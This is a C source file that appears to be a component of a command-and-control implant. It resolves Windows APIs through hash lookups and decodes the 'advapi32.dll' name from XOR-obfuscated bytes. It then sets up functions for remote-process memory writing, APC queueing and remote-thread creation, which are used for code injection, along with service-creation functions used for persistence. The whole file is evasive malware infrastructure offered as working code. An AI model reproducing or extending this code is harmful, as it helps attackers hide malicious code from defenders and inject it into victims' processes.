#include "winapi_types.h"

#include "api_hash.h"
#include "ndll.h"
#include "pico_container.h"
#include "wl_hashes.h"

#include <stddef.h>

wl_winapi g_wl;
static int g_wl_ready;

static const uint8_t advapi32_encoded[] = {0x3b, 0x3e, 0x2c, 0x3b, 0x2a, 0x33,
                                           0x69, 0x68, 0x74, 0x3e, 0x36, 0x36};

#define RESOLVE(base, field, hash)                                             \
  do {                                                                         \
    g_wl.field = (__typeof__(g_wl.field))c2_win_module_symbol_hash(            \
        base, WL_HASH_##hash, 0);                                              \
    if (g_wl.field == NULL)                                                    \
      return -1;                                                               \
  } while (0)

int wl_winapi_init(void) {
  void *kernel32;
  void *advapi32;

  if (g_wl_ready)
    return 0;

  kernel32 = c2_win_module_find_hash(C2_HASH_MOD_KERNEL32);
  if (kernel32 == NULL)
    return -1;

  RESOLVE(kernel32, create_process_w, CREATEPROCESSW);
  RESOLVE(kernel32, resume_thread, RESUMETHREAD);
  RESOLVE(kernel32, terminate_process, TERMINATEPROCESS);
  RESOLVE(kernel32, get_exit_code_process, GETEXITCODEPROCESS);
  RESOLVE(kernel32, create_event_w, CREATEEVENTW);
  RESOLVE(kernel32, set_event, SETEVENT);
  RESOLVE(kernel32, get_tick_count, GETTICKCOUNT);
  RESOLVE(kernel32, get_module_file_name_w, GETMODULEFILENAMEW);
  RESOLVE(kernel32, get_system_directory_w, GETSYSTEMDIRECTORYW);
  RESOLVE(kernel32, get_file_attributes_w, GETFILEATTRIBUTESW);
  RESOLVE(kernel32, get_command_line_w, GETCOMMANDLINEW);
  RESOLVE(kernel32, tls_alloc, TLSALLOC);
  RESOLVE(kernel32, tls_free, TLSFREE);
  RESOLVE(kernel32, tls_set_value, TLSSETVALUE);
  RESOLVE(kernel32, disable_thread_library_calls, DISABLETHREADLIBRARYCALLS);
  RESOLVE(kernel32, wait_for_debug_event, WAITFORDEBUGEVENT);
  RESOLVE(kernel32, continue_debug_event, CONTINUEDEBUGEVENT);
  RESOLVE(kernel32, debug_active_process_stop, DEBUGACTIVEPROCESSSTOP);
  RESOLVE(kernel32, virtual_alloc_ex, VIRTUALALLOCEX);
  RESOLVE(kernel32, virtual_protect_ex, VIRTUALPROTECTEX);
  RESOLVE(kernel32, virtual_free_ex, VIRTUALFREEEX);
  RESOLVE(kernel32, write_process_memory, WRITEPROCESSMEMORY);
  RESOLVE(kernel32, queue_user_apc, QUEUEUSERAPC);
  RESOLVE(kernel32, create_remote_thread, CREATEREMOTETHREAD);
  RESOLVE(kernel32, load_library_a, LOADLIBRARYA);
  RESOLVE(kernel32, get_proc_address, GETPROCADDRESS);

  advapi32 = c2_win_module_load_xor(C2_HASH_MOD_ADVAPI32, advapi32_encoded,
                                    sizeof(advapi32_encoded), 0x5a);
  if (advapi32 == NULL)
    return -1;
  RESOLVE(advapi32, open_sc_manager_w, OPENSCMANAGERW);
  RESOLVE(advapi32, create_service_w, CREATESERVICEW);
  RESOLVE(advapi32, open_service_w, OPENSERVICEW);
  RESOLVE(advapi32, close_service_handle, CLOSESERVICEHANDLE);
  RESOLVE(advapi32, start_service_w, STARTSERVICEW);
  RESOLVE(advapi32, control_service, CONTROLSERVICE);
  RESOLVE(advapi32, delete_service, DELETESERVICE);
  RESOLVE(advapi32, query_service_status, QUERYSERVICESTATUS);
  RESOLVE(advapi32, register_service_ctrl_handler_ex_w,
          REGISTERSERVICECTRLHANDLEREXW);
  RESOLVE(advapi32, set_service_status, SETSERVICESTATUS);
  RESOLVE(advapi32, start_service_ctrl_dispatcher_w,
          STARTSERVICECTRLDISPATCHERW);
  g_wl_ready = 1;
  return 0;
}

#undef RESOLVE

static uintptr_t wl_pico_load_library(const char *name, void *ctx) {
  (void)ctx;
  return (uintptr_t)g_wl.load_library_a(name);
}

static uintptr_t wl_pico_get_proc(uintptr_t module, const char *name,
                                  void *ctx) {
  (void)ctx;
  return (uintptr_t)g_wl.get_proc_address((HMODULE)module, name);
}

int wl_pico_import_ops(pico_import_ops *ops) {
  void *kernel32;

  if (ops == NULL)
    return -1;
  ops->load_library = NULL;
  ops->get_proc = NULL;
  ops->load_library_address = 0;
  ops->get_proc_address = 0;
  ops->ctx = NULL;
  if (g_wl.load_library_a == NULL || g_wl.get_proc_address == NULL) {
    kernel32 = c2_win_module_find_hash(C2_HASH_MOD_KERNEL32);
    if (kernel32 == NULL)
      return -1;
    if (g_wl.load_library_a == NULL) {
      g_wl.load_library_a =
          (__typeof__(g_wl.load_library_a))c2_win_module_symbol_hash(
              kernel32, WL_HASH_LOADLIBRARYA, 0);
    }
    if (g_wl.get_proc_address == NULL) {
      g_wl.get_proc_address =
          (__typeof__(g_wl.get_proc_address))c2_win_module_symbol_hash(
              kernel32, WL_HASH_GETPROCADDRESS, 0);
    }
  }
  if (g_wl.load_library_a == NULL || g_wl.get_proc_address == NULL)
    return -1;
  ops->load_library = wl_pico_load_library;
  ops->get_proc = wl_pico_get_proc;
  ops->load_library_address = (uintptr_t)g_wl.load_library_a;
  ops->get_proc_address = (uintptr_t)g_wl.get_proc_address;
  return 0;
}
